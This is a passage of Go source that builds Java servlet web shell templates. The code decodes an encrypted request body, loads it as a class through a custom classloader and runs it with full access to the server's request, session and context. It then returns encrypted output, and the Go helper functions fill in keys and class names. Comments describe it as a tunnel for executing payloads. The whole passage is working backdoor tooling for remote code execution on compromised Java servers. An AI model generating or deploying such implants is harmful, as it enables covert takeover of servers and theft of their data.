                if(plain==null){response.setStatus(400);return;}
                String output;
                try{
                  byte[] clsBytes=UN(S8(plain));
                  Class<?> clz=new LD({{CLASS}}.class.getClassLoader()).d(clsBytes);
                  Object inst=clz.newInstance();
                  try{java.lang.reflect.Field ctxF=clz.getDeclaredField("ctx");ctxF.setAccessible(true);ctxF.set(inst,new PC(request,response,request.getServletContext(),request.getSession(false)));}catch(Throwable t){}
                  Object result=inst.toString();
                  output=(result==null)?"":String.valueOf(result);
                }catch(Throwable ex){output="ERROR:"+String.valueOf(ex);}
                byte[] resp=BUILD(st.p,"aspa-rsp",UA(output));
                if(resp==null){response.setStatus(500);return;}
                MAP.put("s",new ST(st.k,st.p,st.u,now,true));
                EM(response,"text/plain; charset=utf-8",B64(resp));
                return;
              }
            }
            response.setStatus(400);
        }catch(Throwable _e){
            if(!response.isCommitted())response.setStatus(500);
        }
    }

{{COMMON}}
}
`

// hostCommon 是两条协议共用的响应写出与 PageContext 桥接。
// 隧道执行 payload 时把 PC 实例注入 payload 的 ctx 字段，payload 包装类
// （AspartameEval）会按 javax PageContext 使用 getRequest/getResponse/
// getServletContext 等，与脚本壳行为一致。
const hostCommon = `    static void EM(HttpServletResponse r,String body)throws java.io.IOException{EM(r,"application/octet-stream",body);}
    static void EM(HttpServletResponse r,String ct,String body)throws java.io.IOException{
        r.setContentType(ct);
        r.setHeader("Connection","close");
        r.setHeader("X-Accel-Buffering","no");
        r.setHeader("Cache-Control","no-store");
        java.io.OutputStream os=r.getOutputStream();
        os.write(body.getBytes("UTF-8"));
        os.flush();
    }

    static final class PC extends javax.servlet.jsp.PageContext {
        final HttpServletRequest q;
        final HttpServletResponse s;
        final ServletContext a;
        final HttpSession ss;
        PC(HttpServletRequest q,HttpServletResponse s,ServletContext a,HttpSession ss){this.q=q;this.s=s;this.a=a;this.ss=ss;}
        public javax.servlet.jsp.JspWriter getOut(){return null;}
        public Exception getException(){return null;}
        public Object getPage(){return null;}
        public ServletRequest getRequest(){return q;}
        public ServletResponse getResponse(){return s;}
        public ServletConfig getServletConfig(){return null;}
        public ServletContext getServletContext(){return a;}
        public HttpSession getSession(){return ss;}
        public void handlePageException(Exception e){}
        public void handlePageException(Throwable t){}
        public void include(String p)throws ServletException,java.io.IOException{}
        public void include(String p,boolean f)throws ServletException,java.io.IOException{}
        public void forward(String p)throws ServletException,java.io.IOException{}
        public void forward(String p,boolean f)throws ServletException,java.io.IOException{}
        public void initialize(Servlet servlet,ServletRequest req,ServletResponse resp,String err,boolean needSession,int bufSize,boolean autoFlush)throws java.io.IOException,ServletException{}
        public void release(){}
    }`

func ecdhHostSource(className, hmacB64 string) string {
	s := strings.ReplaceAll(hostECDHTemplate, "{{COMMON}}", hostCommon)
	s = strings.ReplaceAll(s, "{{CLASS}}", className)
	return strings.ReplaceAll(s, "{{HMAC_KEY_B64}}", hmacB64)
}

func magicHostSource(className, keyB64, primeDec string) string {
	s := strings.ReplaceAll(hostMagicTemplate, "{{COMMON}}", hostCommon)
	s = strings.ReplaceAll(s, "{{CLASS}}", className)
	s = strings.ReplaceAll(s, "{{MAGIC_KEY_B64}}", keyB64)
	return strings.ReplaceAll(s, "{{MAGIC_PRIME_DEC}}", primeDec)
}
